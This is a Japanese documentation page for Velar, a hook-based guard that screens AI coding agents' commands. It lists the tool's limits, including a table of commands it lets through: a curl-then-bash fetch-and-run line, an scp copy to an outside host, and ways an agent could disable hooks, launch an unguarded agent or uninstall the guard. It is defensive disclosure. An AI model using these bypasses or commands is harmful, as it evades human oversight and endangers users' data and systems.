# できないこと

[English](./limits.md) · [README に戻る](../README.ja.md)

- **サンドボックスではありません。** 実行する前のコマンドの文字を読むだけです。実行した後にプログラムが何をするかは見えません。
- **スクリプトの中身は開きません。** `bash ./cleanup.sh` や `npm run clean` の中は見ません。
- **前のコマンドは覚えていません。** 1回目の呼び出しで落としたスクリプトを、2回目で動かす形は通ります。
- **エージェントがフックを呼ばなければ、何もできません。** エージェントの設定でフックを切った時などです。AI がフックを切って別のエージェントを起動する書き方は、0.7.0 から、測って分かったものを止めます。別のフォルダや別の機械で起動したエージェントは、そこに Velar が無ければ見えません。
- **0.6.0 までは、AI が自分で Velar を外せました。** `velar uninstall` を AI が打つと通っていました。0.7.0 から止めます。取り外しは、人がターミナルで行います。
- **鍵やパスワードを伏せるのは、コマンドの出力だけです**(0.7.0)。伏せるのは、値の形、すぐ近くの名前、Kubernetes の Secret のような場所から、鍵だと分かったものだけです。値だけを出したもの(`kubectl get secret -o jsonpath=…`、`terraform output -raw x`)は伏せられません。Claude Code では、失敗したコマンドの出力を変えられません。ほかの道具で読んだファイル、画面、エージェント自身の記録には、元の値が残ります。[詳しく](../packages/cli/README.md#keys-and-passwords-in-the-output-of-a-command-070)(英語)
- **記録は、パソコンの持ち主なら全部作り直せます。** `velar report` は、一部の行が変えられたことには気づきますが、全部を書き直されたことは分かりません。
- **止めすぎることも、見逃すこともあります。** 普段の作業をどのくらい止めたかは、[測ったこと](./measured.ja.md)にあります。

エージェント自身の権限の設定や、サンドボックスと一緒に使ってください。[Claude Code での組み合わせ方](../packages/cli/README.md#use-it-together-with-claude-codes-own-permissions-recommended)(英語)

## 止められないと分かっている形

[`guardfall-corpus.ts`](../packages/rules/src/guardfall-corpus.ts) の `KNOWN_LIMITS` に、コマンドと理由を書いています。この一覧が事実と合うことも、テストで確かめています。いくつか挙げます。

| コマンド | 通る理由 |
|---|---|
| `curl -o i.sh https://example.com/i.sh && bash i.sh` | 落としたものの中身が、行に無い |
| `git apply ci.patch` | パッチは、行に名前の出ない CI のファイルを書ける |
| スクリプトの中の `node run.js "terraform destroy"` | `run.js` が前の操作で書かれていて、渡された文字を実行するものでも、Velar には分からない |
| `dropdb shop_test` | どのサーバーのものかは、前の設定（`PGHOST`）で変わる。名前が test なので、手元のものとして通す |
| `docker compose up -d` | コンテナに渡すフォルダは、compose のファイルの中にある |
| `git checkout -- .` | 変更を捨てるが、自分の編集を戻す時に毎日使う |
| `cd /tmp/other && claude -p "fix it"` | 別のフォルダのエージェントには、このプロジェクトのフックが無い。ふつうの使い方なので止めない |
| `claude $OPTS -p "fix it"` | フックを切るオプションかどうかが、行に無い |
| `npm run remove-it` | 前に書いておいた取り外しは、行から見えない。0.7.0 からは `velar uninstall` 自身が断るが、それより古い版を呼び出すものは断れない |
| `scp -r src u@host.example:/tmp/` | 止めるのはリポジトリ全体や固めたもので、1つずつのフォルダやファイルは止めない |

ほかに見つけた時は、[知らせてください](https://github.com/AINEWS05/Velar/issues/new/choose)。悪用されるおそれがあるものは、[非公開のフォーム](../SECURITY.md)を使ってください。

## エージェントごとの違い

| エージェント | 状態 | 分かっていること |
|---|---|---|
| Claude Code | 対応 | 止めた操作は実行されない。Git for Windows の無い Windows では、Claude Code 2.1.309 以降が要る。古い時は `init` が警告する |
| Codex CLI | 対応 | Codex 0.180.0、Linux(WSL2)、2026-12-27 の実測では、Bash・ファイルの書き込み・MCP の呼び出しが止まった。フックが失敗した時と時間切れの時も止まった。**Windows では、Velar 0.7.1 以降が要る。** 0.7.0 までのフックは Windows では起動せず、Codex 0.180.0 では全部止まり、0.144.6 では何も確かめていなかった。0.7.1 では、`codex exec` のコマンドが止まった(0.180.0・0.173.0・0.144.6、Windows 11、2026-12-29)。Windows でのファイルの書き込み、MCP、普段の画面は未測定。ほかの版と OS は未測定。**フォルダとフックを信頼するまで、Codex は何も確かめずに操作を動かす。** `codex exec` は聞いてこない。動いているシェルへ AI が打ち込む文字は、フックに届かない(公式の説明による)。[詳しく](../packages/cli/README.md#codex-cli-support)(英語) |
| GitHub Copilot CLI | 対応 | 1.0.129、Linux(WSL2)、2026-12-27 の実測では、ファイルの読み書き・コマンド・MCP の呼び出しが止まり、理由も AI に届いた。**フックが時間内(60 秒。Claude Code 用のフックを使う時は 30 秒)に答えないと、Copilot CLI は操作を実行する。** これは変えられないので、0.7.0 から、Velar が 8 秒で自分から「止める」と答える。残るのは、パソコンが重い、眠っているなどで、その時間内に Velar が起動もできない時。フォルダを信頼するまで、何も確かめずに動く。ほかの版と OS は未測定。[詳しく](../packages/cli/README.md#github-copilot-cli-and-grok-build-support)(英語) |
| Grok Build(端末) | 対応 | 2.0.25 と 1.0.116、Linux(WSL2)、2026-12-27 の実測では、同じ操作が止まった。AI が動かすスクリプトの中の操作も、フックが失敗した時と時間切れの時も止まった。理由は AI に届くが、スクリプトがファイルを書く時は届かず、1.0.116 では長い理由が途中で切れる。フォルダを信頼するまで、何も確かめずに動く。ほかの版と OS は未測定。[詳しく](../packages/cli/README.md#github-copilot-cli-and-grok-build-support)(英語) |
| Grok Build の画面版(旧 Cursor) | 準備中 | 2026-11-30 に[名前が変わった](https://grok.com/news/cursor-is-now-grok-build)。コードには接続部分(`init --target cursor`)があり、2026-11-29 に Windows の Cursor で一部を試した。そのあとは未測定 |
